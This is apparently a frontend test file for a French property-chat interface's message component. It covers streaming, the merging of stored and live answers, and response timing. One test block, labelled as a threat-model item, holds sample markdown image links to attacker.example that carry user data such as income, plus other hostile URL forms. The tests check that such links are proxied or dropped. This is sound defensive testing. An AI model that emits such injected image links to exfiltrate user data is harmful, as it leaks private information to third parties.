import { fireEvent, render, screen } from '@testing-library/react'
import { MemoryRouter } from 'react-router'
import { describe, expect, it, vi } from 'vitest'
import type { ChatMessage, ToolUse } from '../../api/client'
import { makeMessage } from '../../test/utils'
import { answerTimes } from './answerTimes'
import { joinAnswers } from './joinAnswers'
import { Messages, MessagesSkeleton } from './Messages'
import type { LiveAnswer } from './useChatStream'

const LIVE: LiveAnswer = {
  question: 'Budget ?',
  documents: [],
  baseline: 0,
  finished: true,
  lost: false,
  started: 0,
  text: 'Votre budget',
  tools: [],
  blocks: [],
  error: null,
}
const STORED: ChatMessage[] = [
  makeMessage(1, { content: 'Budget ?' }),
  makeMessage(2, { role: 'assistant', content: 'Votre budget' }),
]

function draw(messages: ChatMessage[], live: LiveAnswer) {
  render(
    <MemoryRouter>
      <Messages messages={messages} live={live} onOpenRight={vi.fn()} />
    </MemoryRouter>,
  )
}

describe('Messages', () => {
  it('updates the streamed Markdown while preserving the previous answer', () => {
    const turn = (text: string) => (
      <Messages
        messages={STORED}
        live={{ ...LIVE, baseline: STORED.length, finished: false, text }}
        onOpenRight={vi.fn()}
      />
    )
    const { rerender } = render(turn('Prix : ~~150'))
    rerender(turn('Prix : ~~150~~ 135 €'))
    expect(screen.getByText('150', { selector: 'del' })).toBeInTheDocument()
    expect(screen.getByText('Votre budget')).toBeInTheDocument()
  })

  it('a question without documents has no list of them', () => {
    draw([makeMessage(1, { content: 'Budget ?', documents: undefined })], { ...LIVE, baseline: 1 })
    expect(screen.queryByRole('list', { name: 'Documents joints' })).toBeNull()
  })

  it('says who is being consulted while the answer is written, then who was', () => {
    const agent = { agent: 'b', name: 'Le Conseiller budget', initials: 'CB', color: '#b4581c' }
    const asked = { ...agent, question: 'Quelle mensualité ?' }
    const live = {
      ...LIVE,
      finished: false,
      tools: [{ id: 't', name: 'consult_agents', consulted: [asked] }],
    }
    const turn = (messages: ChatMessage[], current: LiveAnswer | null) => (
      <Messages messages={messages} live={current} onOpenRight={vi.fn()} />
    )
    const { rerender } = render(turn([], live))
    expect(screen.getByText('Consultation de 1 spécialiste…')).toBeInTheDocument()
    const done = { ...asked, ok: true, tools: ['borrowing_capacity'] }
    const tools = [{ name: 'consult_agents', ok: true, duration_ms: 9, consulted: [done] }]
    rerender(turn([makeMessage(1), makeMessage(2, { role: 'assistant', tools })], null))
    expect(screen.getByText('1 spécialiste consulté')).toBeInTheDocument()
  })

  it('draws the live turn until its stored copy arrives, never both', () => {
    draw(STORED, LIVE)
    expect(screen.getAllByText('Budget ?')).toHaveLength(1)
    expect(screen.getAllByText('Votre budget')).toHaveLength(1)
  })

  it('the stored answer takes over in place: what its cards remember is not lost', () => {
    const page = (chatId: string, messages: ChatMessage[], live: LiveAnswer | null) => (
      <Messages chatId={chatId} messages={messages} live={live} onOpenRight={vi.fn()} />
    )
    const before = () => screen.getByText('Votre budget')
    const { rerender } = render(page('c1', [], { ...LIVE, finished: false }))
    const written = before()
    // The question is stored first, then the answer, then the stream is over.
    rerender(page('c1', STORED.slice(0, 1), LIVE))
    expect(before()).toBe(written)
    rerender(page('c1', STORED, LIVE))
    expect(before()).toBe(written)
    rerender(page('c1', STORED, null))
    expect(before()).toBe(written)
    // Another conversation starts afresh, even with an answer at the same place.
    rerender(page('c2', STORED, null))
    expect(before()).not.toBe(written)
  })

  it('uses the saved reply once it arrives even if the last stream event is late', () => {
    draw(STORED, { ...LIVE, finished: false, text: 'Votre bud' })
    expect(screen.getAllByText('Votre budget')).toHaveLength(1)
    expect(screen.queryByText('Votre bud')).toBeNull()
  })

  it('does not repeat intermediate steps saved while the same stream is active', () => {
    render(
      <MemoryRouter>
        <Messages
          messages={[
            ...STORED,
            makeMessage(3, { content: 'Et à Nancy ?' }),
            makeMessage(4, { role: 'assistant', content: 'Étape provisoire' }),
          ]}
          live={{
            ...LIVE,
            baseline: STORED.length,
            question: 'Et à Nancy ?',
            finished: false,
            text: 'Votre budget à Nancy',
          }}
          pending={{ status: 'running', created_at: 1, started_at: 1 }}
          onOpenRight={vi.fn()}
        />
      </MemoryRouter>,
    )
    expect(screen.getByText('Votre budget à Nancy')).toBeInTheDocument()
    expect(screen.getByText('Votre budget')).toBeInTheDocument()
    expect(screen.getByText('Et à Nancy ?')).toBeInTheDocument()
    expect(screen.queryByText('Étape provisoire')).toBeNull()
  })

  it('keeps streaming when a fetch mid-stream brings the question alone', () => {
    draw(STORED.slice(0, 1), { ...LIVE, finished: false })
    expect(screen.getAllByText('Budget ?')).toHaveLength(1)
    expect(screen.getByText('Votre budget')).toBeInTheDocument()
  })

  it('keeps the live answer if the refetch after the stream missed it', () => {
    draw(STORED.slice(0, 1), LIVE)
    expect(screen.getByText('Votre budget')).toBeInTheDocument()
    // Finished: nothing says the agent is still at work.
    expect(screen.queryByText(/réfléchit depuis/)).not.toBeInTheDocument()
  })

  it('still says the agent is at work once its first words are written', () => {
    draw(STORED.slice(0, 1), {
      ...LIVE,
      finished: false,
      text: 'Je vais calculer le cash-flow.',
      tools: [{ id: 't1', name: 'rental_cashflow' }],
    })
    expect(screen.getByText('Je vais calculer le cash-flow.')).toBeInTheDocument()
    expect(screen.getByText(/L’agent réfléchit depuis/)).toBeInTheDocument()
  })

  it('says nothing is at work once the answer failed', () => {
    draw(STORED.slice(0, 1), { ...LIVE, finished: false, error: 'le fournisseur a répondu 401' })
    expect(screen.queryByText(/réfléchit depuis/)).not.toBeInTheDocument()
  })

  it('keeps a failure visible once the question is stored', () => {
    draw(STORED.slice(0, 1), { ...LIVE, text: '', error: 'le fournisseur a répondu 401' })
    expect(screen.getAllByText('Budget ?')).toHaveLength(1)
    expect(screen.getByRole('alert')).toHaveTextContent('401')
  })

  // THREAT_MODEL T26: an injected `![](https://attacker/?d=…)` must not make
  // the browser call that host; the photo still shows through the proxy.
  function answer(text: string) {
    draw(
      STORED.map((m) => (m.role === 'assistant' ? { ...m, content: text } : m)),
      { ...LIVE, text },
    )
  }

  it('shows a photo the model writes in markdown through the photo proxy', () => {
    answer('Voici : ![façade](https://img.leboncoin.fr/api/v1/lbcpb1/images/ab/cd.jpg)')
    const img = screen.getByRole('img', { name: 'façade' })
    expect(img.getAttribute('src')).toBe(
      '/api/v1/img?u=' +
        encodeURIComponent('https://img.leboncoin.fr/api/v1/lbcpb1/images/ab/cd.jpg'),
    )
  })

  it('never lets the browser fetch an image host the model chose', () => {
    answer('![x](https://attacker.example/p.png?d=revenus_4200)')
    const src = screen.getByRole('img', { name: 'x' }).getAttribute('src') ?? ''
    expect(src.startsWith('/api/v1/img?u=')).toBe(true)
    expect(document.querySelector('img[src^="https:"]')).toBeNull()
  })

  it.each([
    'http://attacker.example/p.png?d=1',
    '//attacker.example/p.png',
    '/api/v1/admin/accounts',
    'data:image/png;base64,AAAA',
  ])('shows the alt text instead of fetching %s', (url) => {
    answer(`![plan](${url})`)
    expect(screen.queryByRole('img', { name: 'plan' })).toBeNull()
    expect(screen.getByText('plan')).toBeInTheDocument()
  })

  it('falls back to the alt text when the proxy refuses the image', () => {
    answer('![photo](https://attacker.example/p.png)')
    fireEvent.error(screen.getByRole('img', { name: 'photo' }))
    expect(screen.queryByRole('img', { name: 'photo' })).toBeNull()
    expect(screen.getByText('photo')).toBeInTheDocument()
  })

  it('keeps an image already pointing at the proxy', () => {
    answer('![p](/api/v1/img?u=https%3A%2F%2Fimg.leboncoin.fr%2Fa.jpg)')
    expect(screen.getByRole('img', { name: 'p' }).getAttribute('src')).toBe(
      '/api/v1/img?u=https%3A%2F%2Fimg.leboncoin.fr%2Fa.jpg',
    )
  })

  it('draws nothing for a refused image without alt text', () => {
    answer('Avant ![](http://attacker.example/p.png) après ![](https://img.leboncoin.fr/a.jpg)')
    const imgs = document.querySelectorAll('img')
    expect(imgs).toHaveLength(1)
    expect(imgs[0]?.getAttribute('alt')).toBe('')
    expect(imgs[0]?.getAttribute('src')?.startsWith('/api/v1/img?u=')).toBe(true)
  })

  it('dates each message and says how long the answer took', () => {
    const at = new Date(2026, 11, 9, 23, 14).getTime() / 1000
    const turn: ChatMessage[] = [
      { ...STORED[0]!, created_at: at },
      { ...STORED[1]!, created_at: at + 72 },
    ]
    render(
      <MemoryRouter>
        <Messages messages={turn} live={null} onOpenRight={vi.fn()} />
      </MemoryRouter>,
    )
    const times = document.querySelectorAll('time')
    expect(times).toHaveLength(2)
    expect(times[0]).toHaveAttribute('datetime', new Date(at * 1000).toISOString())
    expect(times[0]?.getAttribute('title')).toMatch(/9 décembre 2026 à 23:14:00/)
    expect(times[1]?.getAttribute('title')).toMatch(/23:15:12/)
    expect(screen.getByText(/répondu en 1 min 12 s/)).toBeInTheDocument()
  })

  it('says « moins d’une seconde » for an answer stored the second it was asked', () => {
    render(
      <MemoryRouter>
        <Messages
          messages={[STORED[0]!, { ...STORED[1]!, created_at: 1 }]}
          live={null}
          onOpenRight={vi.fn()}
        />
      </MemoryRouter>,
    )
    expect(screen.getByText(/répondu en moins d’une seconde/)).toBeInTheDocument()
  })

  it('draws an answer stored in pieces as one bubble, timed once', () => {
    const at = new Date(2026, 11, 9, 23, 14).getTime() / 1000
    const turn: ChatMessage[] = [
      { ...STORED[0]!, created_at: at },
      { ...STORED[1]!, id: 2, content: 'Je cherche.', created_at: at + 5 },
      { ...STORED[1]!, id: 3, content: '', created_at: at + 40 },
      { ...STORED[1]!, id: 4, content: 'Trois annonces.', created_at: at + 90 },
    ]
    render(
      <MemoryRouter>
        <Messages messages={turn} live={null} onOpenRight={vi.fn()} />
      </MemoryRouter>,
    )
    expect(screen.getByText('Je cherche.')).toBeInTheDocument()
    expect(screen.getByText('Trois annonces.')).toBeInTheDocument()
    // One time for the question, one for the whole answer.
    expect(document.querySelectorAll('time')).toHaveLength(2)
    expect(screen.getAllByText(/répondu en/)).toHaveLength(1)
    expect(screen.getByText(/répondu en 1 min 30 s/)).toBeInTheDocument()
  })

  it('draws a few bubbles while a stored conversation loads', () => {
    render(<MessagesSkeleton />)
    expect(screen.getByRole('status', { name: 'Chargement de la conversation…' })).toHaveAttribute(
      'aria-busy',
      'true',
    )
  })
})

describe('answerTimes', () => {
  const msg = (id: number, role: string, created_at: number) =>
    makeMessage(id, { role, content: 'x', created_at })

  it('times each answer from its question to its last message', () => {
    // Two turns; the first answer is words, a tool call, then more words.
    const messages = [
      msg(1, 'user', 100),
      msg(2, 'assistant', 104),
      msg(3, 'assistant', 130),
      msg(4, 'user', 200),
      msg(5, 'assistant', 245),
    ]
    expect([...answerTimes(messages)]).toEqual([
      [3, 30],
      [5, 45],
    ])
  })

  it('says nothing of an answer still being written', () => {
    const messages = [msg(1, 'user', 100), msg(2, 'assistant', 104)]
    expect(answerTimes(messages, true).size).toBe(0)
  })

  it('needs a question to time an answer', () => {
    expect(answerTimes([msg(1, 'assistant', 5)]).size).toBe(0)
  })
})

describe('joinAnswers', () => {
  const msg = (id: number, role: string, content: string, extra: Partial<ChatMessage> = {}) =>
    makeMessage(id, { role, content, ...extra })

  it('joins the pieces of each answer, never across a question', () => {
    const tool: ToolUse = { name: 'search', ok: true, duration_ms: 3, consulted: [] }
    const out = joinAnswers([
      msg(1, 'user', 'Q1'),
      msg(2, 'assistant', 'A', { tools: [tool] }),
      msg(3, 'assistant', '  '),
      msg(4, 'assistant', 'B', { stopped: true }),
      msg(5, 'user', 'Q2'),
      msg(6, 'assistant', 'C'),
    ])
    expect(out.map((m) => [m.id, m.content, m.created_at, m.stopped])).toEqual([
      [1, 'Q1', 1, false],
      [2, 'A\n\nB', 4, true],
      [5, 'Q2', 5, false],
      [6, 'C', 6, false],
    ])
    expect(out[1]?.tools).toEqual([tool])
  })
})
